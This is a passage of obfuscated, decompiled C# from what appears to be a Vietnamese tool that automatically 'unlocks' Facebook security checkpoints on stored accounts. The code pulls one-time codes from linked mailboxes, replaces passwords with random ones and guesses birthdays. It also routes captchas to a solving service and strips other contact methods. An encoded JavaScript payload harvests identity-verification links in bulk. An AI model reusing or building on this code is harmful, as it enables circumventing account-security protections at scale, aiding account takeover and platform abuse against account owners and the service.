									text12 = "unknow";
									break;
								}
								text12 = "unknow";
								break;
							}
							List<string> list = BBBE7728.method_16("var s='';document.getElementsByName('verification_method').forEach(element => {s+=element.value+'|'}); return s;").ToString().TrimEnd('|')
								.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries)
								.ToList();
							for (int j = 0; j < list.Count; j++)
							{
								text12 = text12 + ADBF772A.smethod_9(list[j]) + "-";
							}
							text12 = text12.TrimEnd('-');
							break;
						}
						text12 = "956";
						if (flag)
						{
							method_124(int_3, "Checkpoint: " + text12);
							if (GClass21.smethod_0("configCheckpoint").method_5("ckbXuatLink956"))
							{
								int num7 = GClass21.smethod_0("configCheckpoint").method_4("nudCountLink956", 1);
								string text17 = GClass21.smethod_0("configCheckpoint").method_1("txtFolderLink956");
								string text18 = GClass6.A9AC3093("bGV0IGxpbmtzQXJyYXkgPSBbXTsKbGV0IG51bXMgPSB7Y291bnRMaW5rfTsKZm9yIChsZXQgaSA9IDA7IGkgPCBudW1zOyBpKyspIHsKICBsZXQgcmVzcG9uc2UgPSBhd2FpdChhd2FpdCBmZXRjaCgiaHR0cHM6Ly93d3cuZmFjZWJvb2suY29tL2FwaS9ncmFwaHFsLyIsIHsKICAgIGhlYWRlcnM6IHsKICAgICAgImFjY2VwdCI6ICIqLyoiLAogICAgICAiYWNjZXB0LWxhbmd1YWdlIjogImVuLVVTLGVuO3E9MC45IiwKICAgICAgImNvbnRlbnQtdHlwZSI6ICJhcHBsaWNhdGlvbi94LXd3dy1mb3JtLXVybGVuY29kZWQiLAogICAgICAicHJpb3JpdHkiOiAidT0xLCBpIiwKICAgICAgInNlYy1jaC1wcmVmZXJzLWNvbG9yLXNjaGVtZSI6ICJsaWdodCIsCiAgICAgICJzZWMtY2gtdWEiOiAiXCJDaHJvbWl1bVwiO3Y9XCIxMjhcIiwgXCJOb3Q7QT1CcmFuZFwiO3Y9XCIyNFwiLCBcIkdvb2dsZSBDaHJvbWVcIjt2PVwiMTI4XCIiLAogICAgICAic2VjLWNoLXVhLWZ1bGwtdmVyc2lvbi1saXN0IjogIlwiQ2hyb21pdW1cIjt2PVwiMTI4LjAuNjYxMy4xMTVcIiwgXCJOb3Q7QT1CcmFuZFwiO3Y9XCIyNC4wLjAuMFwiLCBcIkdvb2dsZSBDaHJvbWVcIjt2PVwiMTI4LjAuNjYxMy4xMTVcIiIsCiAgICAgICJzZWMtY2gtdWEtbW9iaWxlIjogIj8wIiwKICAgICAgInNlYy1jaC11YS1tb2RlbCI6ICJcIlwiIiwKICAgICAgInNlYy1jaC11YS1wbGF0Zm9ybSI6ICJcIldpbmRvd3NcIiIsCiAgICAgICJzZWMtY2gtdWEtcGxhdGZvcm0tdmVyc2lvbiI6ICJcIjEwLjAuMFwiIiwKICAgICAgInNlYy1mZXRjaC1kZXN0IjogImVtcHR5IiwKICAgICAgInNlYy1mZXRjaC1tb2RlIjogImNvcnMiLAogICAgICAic2VjLWZldGNoLXNpdGUiOiAic2FtZS1vcmlnaW4iLAogICAgICAieC1hc2JkLWlkIjogIjEyOTQ3NyIsCiAgICAgICJ4LWZiLWZyaWVuZGx5LW5hbWUiOiAiQ29tZXRJWFRGYWNlYm9va0F1dGhlbnRpY2l0eVdpemFyZFRyaWdnZXJSb290UXVlcnkiLAogICAgICAieC1mYi1sc2QiOiAiT3J3QjZkRGZsYk41SFZoZnVoZklTSCIKICAgIH0sCiAgICByZWZlcnJlcjogImh0dHBzOi8vd3d3LmZhY2Vib29rLmNvbS9jaGVja3BvaW50LzgyODI4MTAzMDkyNzk1Ni8/bmV4dD1odHRwcyUzQSUyRiUyRnd3dy5mYWNlYm9vay5jb20lMkYiLAogICAgcmVmZXJyZXJQb2xpY3k6ICJzdHJpY3Qtb3JpZ2luLXdoZW4tY3Jvc3Mtb3JpZ2luIiwKICAgIGJvZHk6IG5ldyBVUkxTZWFyY2hQYXJhbXMoewogICAgICAiX19hIjogIjEiLAogICAgICAiZmJfZHRzZyI6IHJlcXVpcmUoIkRUU0dJbml0aWFsRGF0YSIpLnRva2VuLAogICAgICAidmFyaWFibGVzIjogSlNPTi5zdHJpbmdpZnkoewogICAgICAgICJpbnB1dCI6IHsKICAgICAgICAgICJhdXRoZW50aWNpdHlfcHJvZHVjdCI6ICJDSEVDS1BPSU5UX0VQU0lMT05fU0VMRklFIiwKICAgICAgICAgICJjb3VudHJ5IjogbnVsbCwKICAgICAgICAgICJsb2NhdGlvbiI6ICJDSEVDS1BPSU5UX0ZSQU1FV09SSyIsCiAgICAgICAgICAibG9nZ2VyX3Nlc3Npb25faWQiOiBudWxsLAogICAgICAgICAgIm1zaXRlX2hhbmRvZmZfaWQiOiBudWxsLAogICAgICAgICAgIm5leHRfdXJpIjogbnVsbCwKICAgICAgICAgICJzZWN1cml0eV90b2tlbiI6IG51bGwsCiAgICAgICAgICAidHJpZ2dlcl9ldmVudF90eXBlIjogIkFVVEhFTlRJQ0lUWV9XSVpBUkRfVFJJR0dFUiIsCiAgICAgICAgICAibnRfY29udGV4dCI6IG51bGwsCiAgICAgICAgICAidHJpZ2dlcl9zZXNzaW9uX2lkIjogIjNlMGYzMjE0LTJhZWItNGQwZS1iY2IwLTI5NDE2OWRhNDQyMCIKICAgICAgICB9LAogICAgICAgICJzY2FsZSI6IDEKICAgICAgfSksCiAgICAgICJzZXJ2ZXJfdGltZXN0YW1wcyI6ICJ0cnVlIiwKICAgICAgImRvY19pZCI6ICI4NTE3MTkyNzY4MzAwODA3IgogICAgfSksCiAgICBtZXRob2Q6ICJQT1NUIiwKICAgIG1vZGU6ICJjb3JzIiwKICAgIGNyZWRlbnRpYWxzOiAiaW5jbHVkZSIKICB9KSkuanNvbigpCiAgbGV0IGxpbmsgPSAiaHR0cHM6Ly9tLmZhY2Vib29rLmNvbS9peHQvcmVuZGVyc2NyZWVuL21zaXRlLz9zZXJpYWxpemVkX3N0YXRlPSIgKyByZXNwb25zZS5kYXRhLml4dF9hdXRoZW50aWNpdHlfd2l6YXJkX3RyaWdnZXIuc2NyZWVuLnZpZXdfbW9kZWwuc2VyaWFsaXplZF9zdGF0ZQogIGNvbnNvbGUubG9nKGxpbmspCiAgbGlua3NBcnJheS5wdXNoKGxpbmspOwp9CnJldHVybiBsaW5rc0FycmF5LmpvaW4oJ3wnKQ==");
								text18 = text18.Replace("{countLink}", num7.ToString());
								List<string> list2 = BBBE7728.method_16(text18).Split('|').ToList()
									.smethod_10();
								if (list2.Count > 0)
								{
									File.WriteAllText(text17 + "\\956-" + BBBE7728.method_36() + "-" + DateTime.Now.ToString("yyyyMMdd-HHmmss") + ".txt", string.Join("\n", list2));
									method_123(int_3, $"Đa\u0303 xuâ\u0301t {list2.Count} link!");
								}
								else
								{
									method_123(int_3, "Không lâ\u0301y đươ\u0323c link!");
								}
								return false;
							}
							bool flag6 = false;
							switch (num)
							{
							case 1:
								flag6 = method_51(BBBE7728, int_3, C8384513);
								break;
							case 2:
								flag6 = A2250A36(BBBE7728, int_3, C8384513);
								break;
							case 3:
							{
								D182BC38 d182BC38_ = new D182BC38(BBBE7728.method_35(), BBBE7728.EE932202(), BBBE7728.String_9, BBBE7728.Int32_1);
								flag6 = method_24(int_3, C8384513, d182BC38_);
								break;
							}
							}
							if (flag6)
							{
								method_124(int_3, "Live");
								method_123(int_3, "Unlock checkpoint success!");
							}
							method_134(int_3, (!flag6) ? 1 : 2);
							return flag6;
						}
						for (int k = 0; k < 2; k++)
						{
							string text19 = BBBE7728.method_5();
							if (!GClass6.smethod_85(text19))
							{
								if (!GClass6.smethod_84(text19))
								{
									if (BBBE7728.C3250D05() == 3)
									{
										break;
									}
									BBBE7728.method_14("https://d.facebook.com/");
									BBBE7728.method_40(2.0);
									continue;
								}
								text12 += "-Tìm hiểu thêm";
								break;
							}
							text12 += "-Bắt đầu";
							break;
						}
						break;
					}
					text12 = "282";
					if (!flag2)
					{
						break;
					}
					method_124(int_3, "Checkpoint: " + text12);
					D182BC38 d182BC38_2 = new D182BC38(BBBE7728.method_35(), BBBE7728.EE932202(), BBBE7728.String_9, BBBE7728.Int32_1);
					method_23(int_3, C8384513, d182BC38_2, "", BBBE7728);
					return false;
				}
				text12 = "vhh";
				break;
			}
			text12 = "spam";
			break;
		}
		goto IL_11e3;
	}

	private bool method_51(A00DA00E a00DA00E_0, int int_3, string string_2)
	{
		return false;
	}

	private bool method_52(A00DA00E a00DA00E_0, int int_3, string DF90C21E)
	{
		string a723FE = method_132(int_3, "cUid").ToLower();
		string text = method_132(int_3, "cPassword");
		string string_2 = method_132(int_3, "cEmail").ToLower();
		string cA08E7A = method_132(int_3, "cPassMail");
		string text2 = method_132(int_3, "cOAuth2");
		A00DA00E a00DA00E = new A00DA00E
		{
			Boolean_2 = true,
			Point_0 = GClass6.A9BF321D(5, 2),
			Point_1 = new Point(-2000, 0),
			Boolean_3 = true,
			A993D784 = "data:,"
		};
		method_123(int_3, DF90C21E + "Unlock checkpoint...");
		a00DA00E_0.method_48();
		if (a00DA00E_0.C3250D05() != 1)
		{
			a00DA00E_0.method_14("https://www.facebook.com");
		}
		string text3 = "";
		string text4 = "";
		int num = 0;
		int num2 = 2;
		int num3 = 0;
		int num4 = 3;
		bool result = false;
		int tickCount = Environment.TickCount;
		int num5 = 600000;
		while (true)
		{
			string text5 = a00DA00E_0.D817272A(0.0, new List<string> { "#checkpointSubmitButton[name=\"submit[Continue]\"]", "#checkpointSubmitButton[name=\"submit[Yes]\"]", "[name=\"password_new\"]", "[href=\"/help/117450615006715\"]" });
			switch (text5)
			{
			case "#checkpointSubmitButton[name=\"submit[Continue]\"]":
				if (a00DA00E_0.method_28("[name=\"verification_method\"]"))
				{
					List<string> list = a00DA00E_0.method_16("var s='';document.getElementsByName('verification_method').forEach(element => {s+=element.value+'|'}); return s;").ToString().TrimEnd('|')
						.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries)
						.ToList();
					string text7 = "";
					for (int i = 0; i < list.Count; i++)
					{
						text7 = text7 + ADBF772A.smethod_9(list[i]) + "-";
					}
					text7 = text7.TrimEnd('-');
					method_124(int_3, "Checkpoint: " + text7);
					if (!list.Contains("37"))
					{
						method_123(int_3, DF90C21E + "Checkpoint: " + text7);
						break;
					}
					if (string_2.IndexOf('@') <= 0)
					{
						method_123(int_3, "Unlock checkpoint fail (Mail không hợp lệ)!");
						break;
					}
					a00DA00E_0.FB967934("[name=\"verification_method\"][value=\"37\"]");
					a00DA00E_0.F51C9FAA("#checkpointSubmitButton");
				}
				else
				{
					if (a00DA00E_0.method_28("[name=\"send_code\"]"))
					{
						if (a00DA00E_0.method_28("[name=\"captcha_response\"]"))
						{
							num3++;
							if (num3 >= num4)
							{
								method_123(int_3, DF90C21E + GClass18.EB2AF72C("Không lấy được otp!"));
								return false;
							}
							string text8 = F2AFC01F.GetOtpFromEmail(1, string_2, cA08E7A, text2, 60, a723FE, text4);
							if (text8 == "fail")
							{
								text8 = method_53(a00DA00E, int_3, 1, 60, text4);
								if (text8 == "fail")
								{
									method_123(int_3, DF90C21E + GClass18.EB2AF72C("Không thể kết nối mail!"));
									return false;
								}
							}
							if (text8 != "" && text8 == text4)
							{
								num++;
								if (num < num2)
								{
									text8 = "";
								}
							}
							if (text8 == "")
							{
								a00DA00E_0.F51C9FAA("[name=\"send_code\"]");
								goto IL_0412;
							}
							text4 = text8;
							a00DA00E_0.method_27("[name=\"captcha_response\"]");
							a00DA00E_0.D4AB1315("[name=\"captcha_response\"]", text8);
							a00DA00E_0.method_40(1.0);
						}
						if (a00DA00E_0.method_28("input[name=\"eindex\"]"))
						{
							List<string> list2 = a00DA00E_0.method_16("arr = []; document.querySelectorAll('input[name=\"eindex\"]').forEach(e => arr.push(e.value)); return arr.join('|');").ToString().Split('|')
								.ToList();
							if (list2[0].Contains("@"))
							{
								string text9 = list2.Where((string string_1) => string_1.Contains(string_2.Substring(string_2.IndexOf('@') - 1, 3)) && string_1.StartsWith(string_2.Substring(0, 1)) && string_1.EndsWith(string_2.Substring(string_2.LastIndexOf('.')))).FirstOrDefault();
								if (string.IsNullOrEmpty(text9))
								{
									method_123(int_3, DF90C21E + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + "!");
									return false;
								}
								text4 = F2AFC01F.GetOtpFromEmail(1, string_2, cA08E7A, text2, 0, a723FE, "");
								if (text4 == "fail")
								{
									text4 = method_53(a00DA00E, int_3, 1, 0);
									if (text4 == "fail")
									{
										method_123(int_3, DF90C21E + GClass18.EB2AF72C("Không thể kết nối mail!"));
										return false;
									}
								}
								a00DA00E_0.FB967934("input[name=\"eindex\"][value=\"" + text9 + "\"]");
								a00DA00E_0.method_40(1.0);
							}
						}
					}
					a00DA00E_0.F51C9FAA(text5);
				}
				goto IL_0412;
			default:
			{
				string text6 = a00DA00E_0.method_13();
				if (!text6.Contains("828281030927956"))
				{
					if (!text6.Contains("1501092823525282"))
					{
						if (!text6.Contains("465803052217681"))
						{
							if (a00DA00E_0.A122683C())
							{
								result = true;
								break;
							}
							goto IL_0412;
						}
						method_124(int_3, "Checkpoint: login");
						method_123(int_3, DF90C21E + "Unlock checkpoint fail");
						break;
					}
					method_124(int_3, "Checkpoint: 282");
					method_123(int_3, DF90C21E + "Checkpoint: 282");
					break;
				}
				method_124(int_3, "Checkpoint: 956");
				method_123(int_3, DF90C21E + "Checkpoint 956!");
				method_134(int_3, 1);
				break;
			}
			case "[name=\"password_new\"]":
				if (!(text3 != ""))
				{
					text3 = GClass6.smethod_75();
					if (a00DA00E_0.method_28("[name=\"password_old\"]"))
					{
						a00DA00E_0.method_27("[name=\"password_old\"]");
						a00DA00E_0.D4AB1315("[name=\"password_old\"]", text);
						a00DA00E_0.method_40(1.0);
					}
					a00DA00E_0.method_27(text5);
					a00DA00E_0.D4AB1315(text5, text3);
					a00DA00E_0.method_40(1.0);
					a00DA00E_0.method_27("[name=\"password_confirm\"]");
					a00DA00E_0.D4AB1315("[name=\"password_confirm\"]", text3);
					A5325FBA(int_3, "cPassword", text3, "pass");
					a00DA00E_0.String_3 = text3;
					a00DA00E_0.F51C9FAA("#checkpointSubmitButton[name=\"submit[Next]\"]");
					goto IL_0412;
				}
				A5325FBA(int_3, "cPassword", text, "pass");
				a00DA00E_0.String_3 = text;
				method_123(int_3, "Unlock checkpoint fail (Lỗi đổi pass mới)!");
				break;
			case "#checkpointSubmitButton[name=\"submit[Yes]\"]":
				a00DA00E_0.F51C9FAA(text5);
				goto IL_0412;
			case "[href=\"/help/117450615006715\"]":
				{
					method_124(int_3, "Checkpoint: login");
					method_123(int_3, "Unlock checkpoint fail (Không phương thức giải)!");
					break;
				}
				IL_0412:
				if (Environment.TickCount - tickCount < num5)
				{
					goto IL_0426;
				}
				method_123(int_3, "Unlock checkpoint fail (Timeout)!");
				break;
			}
			break;
			IL_0426:
			a00DA00E_0.method_40(2.0);
			a00DA00E_0.D38FD12D("#checkpointSubmitButton[disabled]", 30);
		}
		a00DA00E_0.method_49();
		a00DA00E.method_31();
		return result;
	}

	private bool A2250A36(A00DA00E A38E0E8E, int int_3, string EB1670B2)
	{
		string a723FE = method_132(int_3, "cUid").ToLower();
		string text = method_132(int_3, "cEmail").ToLower();
		string cA08E7A = method_132(int_3, "cPassMail");
		string text2 = method_132(int_3, "cOAuth2");
		A00DA00E a00DA00E = new A00DA00E
		{
			Boolean_2 = true,
			Point_0 = GClass6.A9BF321D(5, 2),
			Point_1 = new Point(-2000, 0),
			Boolean_3 = true,
			A993D784 = "data:,"
		};
		string text3 = method_132(int_3, "cBirthday");
		string text4 = "";
		string text5 = "";
		string text6 = "";
		int num = 0;
		method_123(int_3, EB1670B2 + "Unlock 956...");
		A38E0E8E.B33FF529();
		A38E0E8E.method_48();
		A38E0E8E.method_14("https://facebook.com/");
		string text7 = "";
		int num2 = 0;
		int num3 = 2;
		string text8 = "";
		int num4 = 0;
		int num5 = 3;
		bool result = false;
		int tickCount = Environment.TickCount;
		int num6 = 600000;
		while (!A38E0E8E.method_4())
		{
			string text9 = A38E0E8E.method_13();
			if (!text9.Contains("1501092823525282"))
			{
				string text10 = A38E0E8E.D817272A(3.0, new List<string>
				{
					"[role=\"progressbar\"]", "[aria-label=\"Confirm your identity\"] [value*=\"@\"]", "[aria-label=\"Confirm your identity\"] [aria-label=\"Confirmation code\"] input", "[aria-label=\"Close\"]", "[aria-label=\"Next\"],[aria-label=\"Tiếp\"]", "[aria-label=\"Get started\"],[aria-label=\"Get Started\"],[aria-label=\"Start security steps\"],[aria-label=\"Bắt đầu\"]", "[aria-label=\"Get code\"],[aria-label=\"Nhận mã\"]", "[aria-label=\"Type or paste code\"],[aria-label=\"Nhập hoặc dán mã\"]", "[aria-label=\"Enter new password\"]", "[aria-label=\"Back to Facebook\"],[aria-label=\"Quay lại Facebook\"]",
					"[role=\"dialog\"][aria-label=\"Do you want to exit?\"] [aria-label=\"Back\"]"
				});
				string text11 = text10;
				string text12 = text11;
				uint num7 = Class145.AE114F16(text12);
				if (num7 <= 1880862350)
				{
					if (num7 <= 1751384147)
					{
						if (num7 != 361401288)
						{
							if (num7 == 1751384147 && text12 == "[aria-label=\"Get code\"],[aria-label=\"Nhận mã\"]")
							{
								goto IL_07f9;
							}
						}
						else if (text12 == "[aria-label=\"Close\"]")
						{
							if (!A38E0E8E.method_28("[aria-label=\"Loading...\"][role=\"dialog\"]"))
							{
								if (A38E0E8E.method_28("[href*=\"facebook.com/help/contact/571927962827151\"]"))
								{
									method_123(int_3, "Checkpoint: 956 (fb block)");
									method_124(int_3, "Checkpoint: 956 (fb block)");
									break;
								}
								if (A38E0E8E.method_28("[role=\"dialog\"] [aria-label=\"Confirm\"]:not([aria-disabled=\"true\"])"))
								{
									text10 = "[role=\"dialog\"] [aria-label=\"Confirm\"]:not([aria-disabled=\"true\"])";
								}
								A38E0E8E.FB967934(text10);
							}
							goto IL_0bdf;
						}
					}
					else
					{
						if (num7 != 1792331266)
						{
							if (num7 != 1821727478)
							{
								if (num7 != 1880862350 || !(text12 == "[role=\"progressbar\"]"))
								{
									goto IL_0906;
								}
								if (A38E0E8E.A122683C())
								{
									result = true;
									break;
								}
							}
							else
							{
								if (!(text12 == "[aria-label=\"Get started\"],[aria-label=\"Get Started\"],[aria-label=\"Start security steps\"],[aria-label=\"Bắt đầu\"]"))
								{
									goto IL_0906;
								}
								if (A38E0E8E.method_29("help us confirm your identity"))
								{
									text8 = text8 + ((text8 == "") ? "" : "-") + "Xmdt";
									method_123(int_3, "Checkpoint: 956 (" + text8 + ")");
									method_124(int_3, "Checkpoint: 956 (" + text8 + ")");
									break;
								}
								A38E0E8E.FB967934(text10);
							}
							goto IL_0bdf;
						}
						if (text12 == "[aria-label=\"Confirm your identity\"] [aria-label=\"Confirmation code\"] input")
						{
							goto IL_0347;
						}
					}
				}
				else if (num7 <= 2937712415u)
				{
					if (num7 != 2009751771)
					{
						if (num7 != 2282888910u)
						{
							if (num7 == 2937712415u && text12 == "[aria-label=\"Type or paste code\"],[aria-label=\"Nhập hoặc dán mã\"]")
							{
								goto IL_0347;
							}
						}
						else if (text12 == "[aria-label=\"Next\"],[aria-label=\"Tiếp\"]")
						{
							if (A38E0E8E.method_28("//*[text()=\"Enter your birthday\" or text()=\"Enter your date of birth\"]"))
							{
								if (text3 == "" || text3.Split('/').Length < 3)
								{
									method_123(int_3, "Checkpoint ngày sinh (Không có ngày sinh)!");
									break;
								}
								num++;
								if (num == 1)
								{
									text4 = text3.Split('/')[1];
									text5 = text3.Split('/')[0];
									text6 = text3.Split('/')[2];
								}
								else
								{
									if (num != 2)
									{
										method_123(int_3, "Checkpoint ngày sinh (Sai ngày sinh)!");
										break;
									}
									text4 = text3.Split('/')[0];
									text5 = text3.Split('/')[1];
									text6 = text3.Split('/')[2];
								}
								if (text4.Length == 1)
								{
									text4 = "0" + text4;
								}
								if (text5.Length == 1)
								{
									text5 = "0" + text5;
								}
								A38E0E8E.method_27("[aria-label=\"day\"] input[type=\"text\"]");
								A38E0E8E.D4AB1315("[aria-label=\"day\"] input[type=\"text\"]", text4);
								A38E0E8E.method_40(1.0);
								A38E0E8E.method_27("[aria-label=\"month\"] input[type=\"text\"]");
								A38E0E8E.D4AB1315("[aria-label=\"month\"] input[type=\"text\"]", text5);
								A38E0E8E.method_40(1.0);
								A38E0E8E.method_27("[aria-label=\"year\"] input[type=\"text\"]");
								A38E0E8E.D4AB1315("[aria-label=\"year\"] input[type=\"text\"]", text6);
								A38E0E8E.method_40(1.0);
							}
							A38E0E8E.FB967934(text10);
							goto IL_0bdf;
						}
					}
					else if (text12 == "[aria-label=\"Enter new password\"]")
					{
						string text13 = "";
						string text14 = "";
						for (int i = 0; i < 5; i++)
						{
							if (!(text13 != ""))
							{
								goto IL_0705;
							}
							A38E0E8E.FB967934("[aria-label=\"Save changes\"],[aria-label=\"Confirm password\"]");
							bool flag = false;
							int num8 = 0;
							while (true)
							{
								if (num8 < 60)
								{
									if (!A38E0E8E.method_28("//*[contains(text(),\"Your new login\")]"))
									{
										if (A38E0E8E.method_28("//*[contains(text(),\"Error performing query\")]") || A38E0E8E.method_28("//*[contains(text(),\"Something went wrong\")]"))
										{
											break;
										}
										if (!A38E0E8E.method_28("[aria-label=\"Close\"]"))
										{
											A38E0E8E.method_40(1.0);
											num8++;
											continue;
										}
										A38E0E8E.F51C9FAA("[aria-label=\"Close\"]");
									}
									else
									{
										flag = true;
									}
								}
								if (!flag)
								{
									goto IL_0705;
								}
								goto IL_0bdf;
							}
							goto IL_0cf4;
							IL_0705:
							if (!(text14 != A38E0E8E.method_16("return document.documentElement.innerText;").ToString()))
							{
								continue;
							}
							if (!A38E0E8E.method_13().Contains("1501092823525282"))
							{
								text13 = GClass6.smethod_75();
								A38E0E8E.method_27("input[type=\"password\"]");
								A38E0E8E.D4AB1315("input[type=\"password\"]", text13);
								A5325FBA(int_3, "cPassword", text13, "pass");
								A38E0E8E.String_3 = text13;
								A38E0E8E.method_40(1.0);
								text14 = A38E0E8E.method_16("return document.documentElement.innerText;").ToString();
								continue;
							}
							goto IL_0d16;
						}
						goto IL_0bdf;
					}
				}
				else if (num7 != 3438714969u)
				{
					if (num7 != 3474437577u)
					{
						if (num7 == 4128441967u && text12 == "[role=\"dialog\"][aria-label=\"Do you want to exit?\"] [aria-label=\"Back\"]")
						{
							A38E0E8E.F51C9FAA(text10);
							goto IL_0bdf;
						}
					}
					else if (text12 == "[aria-label=\"Confirm your identity\"] [value*=\"@\"]")
					{
						goto IL_07f9;
					}
				}
				else if (text12 == "[aria-label=\"Back to Facebook\"],[aria-label=\"Quay lại Facebook\"]")
				{
					if (A38E0E8E.A122683C())
					{
						result = true;
					}
					else
					{
						method_123(int_3, "Unlock checkpoint fail (1)!");
					}
					break;
				}
				goto IL_0906;
			}
			method_124(int_3, "Checkpoint: 282");
			method_123(int_3, EB1670B2 + "Checkpoint: 282");
			break;
			IL_07f9:
			string text15 = text.Substring(text.IndexOf('@') - 1, 3);
			if (A38E0E8E.method_28("//*[contains(text(),\"" + text15 + "\")]"))
			{
				text7 = F2AFC01F.GetOtpFromEmail(1, text, cA08E7A, text2, 0, a723FE, "");
				if (text7 == "fail")
				{
					text7 = method_53(a00DA00E, int_3, 1, 0);
					if (text7 == "fail")
					{
						method_123(int_3, EB1670B2 + GClass18.EB2AF72C("Không thể kết nối mail!"));
						break;
					}
				}
				A38E0E8E.FB967934("//*[contains(text(),\"" + text15 + "\")]");
				A38E0E8E.method_40(1.0);
				string text10 = A38E0E8E.D817272A(0.0, new List<string> { "[aria-label=\"Get code\"],[aria-label=\"Nhận mã\"]", "[aria-label=\"Next\"]" });
				A38E0E8E.FB967934(text10);
				A38E0E8E.method_40(2.0);
				A38E0E8E.D38FD12D("[aria-label=\"Next\"] [data-visualcompletion=\"loading-state\"]", 60);
				goto IL_0bdf;
			}
			method_123(int_3, EB1670B2 + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + "!");
			break;
			IL_0d16:
			method_124(int_3, "Checkpoint: 282");
			method_123(int_3, EB1670B2 + "Checkpoint: 282");
			break;
			IL_0cf4:
			if (A38E0E8E.A122683C())
			{
				result = true;
			}
			else
			{
				method_123(int_3, "Unlock checkpoint fail (3)!");
			}
			break;
			IL_0906:
			if (A38E0E8E.method_28("//*[contains(text(),\"verification challenge\")]"))
			{
				if (A38E0E8E.method_16("return document.querySelector('input[type=\"text\"]').value+'';").ToString() != "")
				{
					A38E0E8E.F49F5326();
				}
				else
				{
					int a420882F = GClass21.smethod_0("configCheckpoint").method_4("typeCaptcha");
					string text16 = GClass21.smethod_0("configCheckpoint").method_1("txtCaptcha_" + a420882F);
					if (text16 == "" && !EFB30E90.D83C5C1A(GClass21.smethod_0("configCheckpoint").method_1("txtCaptcha_4")))
					{
						method_123(int_3, "Facebook bắt giải captcha!");
						break;
					}
					string value = Regex.Match(A38E0E8E.method_5(), "src=\"(https://www.facebook.com/captcha/tfbimage.*?)\"").Groups[1].Value;
					string text17 = GClass6.AF8E4724(A38E0E8E.method_35(), value);
					if (text17 == "")
					{
						Refresh();
					}
					else
					{
						string text18 = GClass2.smethod_0(a420882F, text16, text17);
						if (text18 != "")
						{
							A38E0E8E.D4AB1315("input[type=\"text\"]", text18);
							A38E0E8E.method_40(1.0);
							A38E0E8E.F51C9FAA("[aria-label=\"Confirm\"]");
						}
						else
						{
							A38E0E8E.F49F5326();
						}
					}
				}
			}
			else
			{
				if (A38E0E8E.method_28("//*[text()=\"No longer available\"]"))
				{
					method_123(int_3, "Không có phương thức giải!");
					break;
				}
				if (A38E0E8E.method_28("//*[contains(text(),\"t remove anything\") or contains(text(),\"t Remove Anything\")]"))
				{
					if (GClass21.smethod_0("configCheckpoint").method_5("ckbDeleteContact"))
					{
						A38E0E8E.method_16("var email = '" + text + "'; document.querySelectorAll('[role=\"listitem\"]').forEach(e => {if(!e.innerText.toLowerCase().includes(email.toLowerCase())) e.querySelector('[role=\"checkbox\"]').click()})");
						A38E0E8E.method_40(1.0);
						A38E0E8E.FB967934("[aria-label=\"Confirm\"]");
					}
					else
					{
						A38E0E8E.FB967934("//*[contains(text(),\"t remove anything\") or contains(text(),\"t Remove Anything\")]");
					}
				}
				else if (A38E0E8E.method_28("[role=\"dialog\"] [aria-label=\"Confirm\"]:not([aria-disabled=\"true\"])"))
				{
					A38E0E8E.FB967934("[role=\"dialog\"] [aria-label=\"Confirm\"]:not([aria-disabled=\"true\"])");
				}
				else
				{
					if (!A38E0E8E.method_28("//*[text()=\"Confirm\"]"))
					{
						if (A38E0E8E.method_28("//*[text()=\"Enter your birthday\" or text()=\"Enter your date of birth\"]"))
						{
							text8 = "Birthday";
							if (text3.Split('/').Length == 3)
							{
								A38E0E8E.FB967934("//*[text()=\"Enter your birthday\" or text()=\"Enter your date of birth\"]");
								goto IL_0bdf;
							}
						}
						if (A38E0E8E.method_28("//*[text()=\"Get a code by email\" or text()=\"Nhận mã qua email\"]"))
						{
							text8 = text8 + ((text8 == "") ? "" : "-") + "Otp mail";
							if (text != "")
							{
								A38E0E8E.FB967934("//*[text()=\"Get a code by email\" or text()=\"Nhận mã qua email\"]");
								goto IL_0bdf;
							}
						}
						if (A38E0E8E.method_28("//*[text()=\"Confirm your identity\" or text()=\"Xác nhận danh tính của bạn\"]"))
						{
							text8 = text8 + ((text8 == "") ? "" : "-") + "Xmdt";
						}
						if (A38E0E8E.method_28("//*[text()=\"Get a code on your phone\"]"))
						{
							text8 = text8 + ((text8 == "") ? "" : "-") + "Phone";
						}
						if (A38E0E8E.method_28("//*[text()=\"Verify your credit card\"]"))
						{
							text8 = text8 + ((text8 == "") ? "" : "-") + "Verify card";
						}
						if (text8 != "")
						{
							method_123(int_3, "Checkpoint: 956 (" + text8 + ")");
							method_124(int_3, "Checkpoint: 956 (" + text8 + ")");
							break;
						}
						if (A38E0E8E.A122683C())
						{
							result = true;
							break;
						}
						string text19 = A38E0E8E.method_5();
						if (GClass6.smethod_84(text19))
						{
							method_124(int_3, "Checkpoint: 956-Tìm hiểu thêm");
							method_123(int_3, "Checkpoint: 956-Tìm hiểu thêm");
						}
						else
						{
							method_123(int_3, "Unlock checkpoint fail (2)!");
						}
						break;
					}
					A38E0E8E.FB967934("//*[text()=\"Confirm\"]");
				}
			}
			goto IL_0bdf;
			IL_0347:
			num4++;
			if (num4 <= num5)
			{
				string text20 = A38E0E8E.D817272A(0.0, new List<string> { "//*[contains(text(),\"Resend code\")]", "//*[contains(text(),\"Get a new code\")]", "//*[contains(text(),\"Gửi lại mã\")]" });
				if (text20 != "")
				{
					A38E0E8E.FB967934(text20);
				}
				string text21 = F2AFC01F.GetOtpFromEmail(1, text, cA08E7A, text2, 60, a723FE, text7);
				if (text21 == "fail")
				{
					text21 = method_53(a00DA00E, int_3, 1);
					if (text21 == "fail")
					{
						method_123(int_3, EB1670B2 + GClass18.EB2AF72C("Không thể kết nối mail!"));
						break;
					}
				}
				if (text21 != "" && text21 == text7)
				{
					num2++;
					if (num2 < num3)
					{
						text21 = "";
					}
				}
				if (text21 == "")
				{
					A38E0E8E.FB967934(text20);
				}
				else
				{
					text7 = text21;
					A38E0E8E.method_27("input[type=\"text\"]");
					A38E0E8E.D4AB1315("input[type=\"text\"]", text21);
					A38E0E8E.method_40(1.0);
					A38E0E8E.F51C9FAA("[aria-label=\"Submit\"],[aria-label=\"Gửi\"],[aria-label=\"Next\"]:not([aria-disabled=\"true\"])");
				}
				goto IL_0bdf;
			}
			method_123(int_3, EB1670B2 + GClass18.EB2AF72C("Không lấy được otp!"));
			break;
			IL_0bdf:
			if (Environment.TickCount - tickCount < num6)
			{
				A38E0E8E.method_40(2.0);
				continue;
			}
			method_123(int_3, "Unlock checkpoint fail (Timeout)!");
